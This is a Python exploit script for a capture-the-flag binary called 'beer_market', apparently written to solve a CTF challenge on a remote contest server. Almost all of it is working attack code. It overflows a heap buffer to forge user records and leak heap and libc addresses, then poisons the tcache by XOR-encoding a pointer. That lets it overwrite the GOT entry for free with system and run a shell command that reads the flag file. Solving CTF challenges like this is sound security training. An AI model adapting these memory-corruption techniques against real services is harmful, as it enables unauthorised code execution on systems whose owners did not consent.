#!/usr/bin/env python3
"""Exploit the heap overflow and tcache poisoning in beer_market."""
import argparse
import os
import re
import socket
import struct

HOST = "tcp.tasks.sslctf.ru"
PORT = 14834
LIBC = {
    "free": 0xADE30, "system": 0x58750, "putchar": 0x89DC0,
    "puts": 0x87CC0, "printf": 0x60100, "getchar": 0x8F1E0,
    "stdout_obj": 0x2055C0, "stdin_obj": 0x2048E0,
    "stderr_obj": 0x2054E0, "__stack_chk_fail": 0x138120,
    "read": 0x11BD20, "calloc": 0xAE8A0, "malloc": 0xAD750,
    "realloc": 0xAE1A0, "setvbuf": 0x88630, "scanf": 0x662A0,
    "exit": 0x47BA0,
}
GOT_FREE = 0x406000
BSS_CURRENT_USER = 0x4060D0
ADMIN_PASSWORD = b"p4ssw0rd"


class Tube:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=8)
        self.s.settimeout(8)
        self.buf = bytearray()

    def until(self, marker):
        while marker not in self.buf:
            data = self.s.recv(4096)
            if not data:
                raise EOFError(f"peer closed before marker {marker!r}")
            self.buf.extend(data)
        end = self.buf.index(marker) + len(marker)
        out = bytes(self.buf[:end])
        del self.buf[:end]
        return out

    def send(self, data):
        self.s.sendall(data)

    def line(self, data):
        self.send(data + b"\n")

    def close(self):
        try:
            self.s.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass
        self.s.close()

    def register(self, username, password):
        self.until(b"Username (max 640 bytes): ")
        self.line(username)
        self.until(b"Password (max 32): ")
        self.line(password)
        self.until(b">")

    def login(self, username, password):
        self.line(b"1")
        self.until(b"Username (max 640 bytes): ")
        self.line(username)
        self.until(b"Password (max 32): ")
        self.line(password)
        return self.until(b">")

    def logout(self, admin=False):
        self.line(b"2" if admin else b"5")
        self.until(b">")

    def new_beer(self, data, cost=1, long=False):
        self.line(b"1")
        self.until(b"Name: ")
        if long:
            if len(data) != 256:
                raise ValueError("overflow input must be exactly 256 bytes")
            self.send(data)
        else:
            self.line(data)
        self.until(b"Cost: ")
        self.line(str(cost).encode())
        out = self.until(b" successfully created\n")
        self.until(b">")
        return out

    def buy(self, index):
        self.line(b"1")
        self.until(b">")
        self.line(str(index).encode())
        self.until(b">")

    def drink(self, index):
        self.line(b"2")
        self.until(b">")
        self.line(str(index).encode())
        return self.until(b">")

    def profile_leak(self):
        self.line(b"4")
        data = self.until(b"\nBalance: ")
        self.until(b">")
        return data.split(b"Username: ", 1)[1].rsplit(b"\nBalance: ", 1)[0]

    def username_leak_login(self, raw_username, password):
        self.line(b"1")
        self.until(b"Username (max 640 bytes): ")
        self.line(raw_username)
        self.until(b"Password (max 32): ")
        self.line(password)
        return self.until(b">")


def make_overflow(name, user_name_ptr, password, balance, beers_ptr, is_admin,
                  beer_store_addr=None, data_ptr=None, size=0, capacity=10):
    payload = bytearray(b"A" * 255)
    payload[0:2] = name + b"\0"
    struct.pack_into("<I", payload, 0x80, 1)
    payload[0x84] = 0
    user = 0x90
    struct.pack_into("<Q", payload, user, user_name_ptr)
    payload[user + 8:user + 40] = password[:31].ljust(32, b"\0")
    struct.pack_into("<I", payload, user + 0x28, balance)
    struct.pack_into("<I", payload, user + 0x2c, 0)
    struct.pack_into("<Q", payload, user + 0x30, beers_ptr)
    payload[user + 0x38] = is_admin
    if beer_store_addr is not None:
        off = user + 0x50
        struct.pack_into("<Q", payload, off, data_ptr)
        struct.pack_into("<Q", payload, off + 8, size)
        struct.pack_into("<Q", payload, off + 0x10, capacity)
    return bytes(payload) + b"\n"


def ptr_leak(data):
    if not data or len(data) > 8:
        raise ValueError(f"unexpected pointer leak length {len(data)}")
    return int.from_bytes(data, "little")


def make_trigger():
    return b"T" * 56 + b"\x01"


def make_got_payload(libc_base, vaddr, waddr, trigger1_addr, system_off):
    slots = [
        libc_base + system_off, libc_base + LIBC["putchar"], 0,
        libc_base + LIBC["puts"], 0, libc_base + LIBC["__stack_chk_fail"],
        libc_base + LIBC["printf"], 0, libc_base + LIBC["read"],
        libc_base + LIBC["calloc"], 0, libc_base + LIBC["getchar"], 0,
        libc_base + LIBC["malloc"], libc_base + LIBC["realloc"],
        libc_base + LIBC["setvbuf"], libc_base + LIBC["scanf"],
        libc_base + LIBC["exit"],
    ]
    out = bytearray(255)
    for i, value in enumerate(slots):
        struct.pack_into("<Q", out, i * 8, value)
    struct.pack_into("<Q", out, 0x90, 0)
    struct.pack_into("<Q", out, 0x98, 0)
    struct.pack_into("<Q", out, 0xA0, libc_base + LIBC["stdout_obj"])
    struct.pack_into("<Q", out, 0xA8, 0)
    struct.pack_into("<Q", out, 0xB0, libc_base + LIBC["stdin_obj"])
    struct.pack_into("<Q", out, 0xB8, 0)
    struct.pack_into("<Q", out, 0xC0, libc_base + LIBC["stderr_obj"])
    struct.pack_into("<Q", out, 0xC8, trigger1_addr)
    struct.pack_into("<Q", out, 0xD0, waddr)
    for offset in (0xD8, 0xE0, 0xE8, 0xF0):
        struct.pack_into("<Q", out, offset, 0)
    out[0xF8:0xFF] = b"\0" * 7
    return bytes(out) + b"\n"


def exploit(host, port, out_path):
    tube = Tube(host, port)
    try:
        tube.until(b">")
        tube.line(b"2")
        tube.register(b"vuser", b"vpass")
        tube.login(b"admin", ADMIN_PASSWORD)
        payload = make_overflow(b"C", 0x403840, b"vpass", 0x539,
                                BSS_CURRENT_USER, 1)
        tube.new_beer(payload, 1, long=True)
        tube.logout(admin=True)

        tube.line(b"2")
        tube.register(b"wuser", b"wpass")
        tube.login(b"wuser", b"wpass")
        tube.buy(11)
        tube.drink(1)
        tube.logout()

        tube.username_leak_login(b"Heineken", b"vpass")
        payload = make_overflow(b"C", BSS_CURRENT_USER, b"vpass", 0x539,
                                BSS_CURRENT_USER, 0)
        tube.new_beer(payload, 1, long=True)
        vaddr = ptr_leak(tube.profile_leak())
        waddr = vaddr + 0x180
        aaddr = vaddr - 0x180
        beer10 = aaddr - 0x90
        if vaddr & 0xf:
            raise ValueError("heap leak is not 16-byte aligned")

        tube.logout()
        tube.login(b"admin", ADMIN_PASSWORD)
        tube.new_beer(make_trigger(), 1)
        trigger1 = vaddr + 0xF0
        tube.new_beer(make_trigger(), 1)
        xaddr, yaddr, cmdaddr = vaddr + 0x300, vaddr + 0x390, vaddr + 0x420
        tube.new_beer(b"X", 1)
        tube.new_beer(b"Y", 1)
        tube.new_beer(b"cat /app/flag.txt\0", 1)

        tube.logout(admin=True)
        tube.login(b"wuser", b"wpass")
        tube.buy(14)
        tube.buy(15)
        tube.buy(10)
        tube.drink(2)
        tube.drink(1)
        tube.drink(1)
        tube.buy(13)
        tube.logout()

        tube.login(b"admin", ADMIN_PASSWORD)
        payload = make_overflow(b"B", 0x406000, ADMIN_PASSWORD, 0x539,
                                aaddr + 0x50, 0,
                                beer_store_addr=aaddr + 0x50,
                                data_ptr=0x4060C8, size=0, capacity=10)
        tube.new_beer(payload, 1, long=True)
        free_leak = ptr_leak(tube.profile_leak())
        libc_base = free_leak - LIBC["free"]
        if libc_base & 0xfff:
            raise ValueError("free leak does not match reference libc offset")

        tube.buy(11)
        tube.buy(12)
        encoded = GOT_FREE ^ (yaddr >> 12)
        payload = bytearray(b"A" * 255)
        payload[:2] = b"R\0"
        struct.pack_into("<I", payload, 0x80, 1)
        payload[0x84] = 0
        struct.pack_into("<Q", payload, 0x90, encoded)
        tube.new_beer(bytes(payload) + b"\n", 1, long=True)
        tube.new_beer(b"S", 1)
        got = make_got_payload(libc_base, vaddr, waddr, trigger1,
                              LIBC["system"])
        tube.new_beer(got, 1, long=True)

        result = tube.drink(1)
        tube.s.settimeout(1.0)
        while True:
            try:
                chunk = tube.s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            result += chunk
        clean_result = re.sub(rb"\x1b\[[0-?]*[ -/]*[@-~]", b"", result)
        match = re.search(rb"[A-Za-z0-9_.-]+\{[^\r\n{}]+\}", clean_result)
        if not match:
            raise ValueError("no flag-shaped output captured")
        data = match.group(0) + b"\n"
        fd = os.open(out_path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
        with os.fdopen(fd, "wb") as output:
            output.write(data)
        os.chmod(out_path, 0o600)
        print(match.group(0).decode())
    finally:
        tube.close()


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", default=HOST)
    parser.add_argument("--port", type=int, default=PORT)
    parser.add_argument("--out", default="flag.txt")
    parser.add_argument("--free-offset", type=lambda value: int(value, 0),
                        default=LIBC["free"])
    parser.add_argument("--system-offset", type=lambda value: int(value, 0),
                        default=LIBC["system"])
    args = parser.parse_args()
    LIBC["free"] = args.free_offset
    LIBC["system"] = args.system_offset
    exploit(args.host, args.port, args.out)


if __name__ == "__main__":
    main()
